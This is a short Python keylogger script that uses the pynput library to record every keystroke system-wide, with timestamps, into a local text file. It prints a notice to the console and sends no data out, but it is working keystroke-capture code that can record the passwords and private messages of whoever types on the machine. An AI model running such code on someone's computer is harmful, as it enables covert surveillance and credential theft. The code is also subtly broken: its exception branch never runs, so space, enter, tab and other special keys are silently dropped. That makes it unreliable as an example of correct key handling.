from pynput import keyboard
from datetime import datetime

def keystroke(key):
    timestamp = datetime.now().strftime("[%H:%M:%S] ")

    with open("keyfile.txt", "a") as logKey:
        try:
            if hasattr(key, 'char') and key.char is not None:
                logKey.write(timestamp + key.char)
        except AttributeError:
            if key == keyboard.Key.space:
                logKey.write(timestamp + " ")
            elif key == keyboard.Key.enter:
                logKey.write(timestamp + "\n")
            elif key == keyboard.Key.tab:
                logKey.write(timestamp + "\t")
            else:
                logKey.write(timestamp + f"[{key}]")

if __name__ == "__main__":
    print("Logging keys... Press Ctrl+C to stop.")
    with keyboard.Listener(on_press=keystroke) as listener:
        listener.join()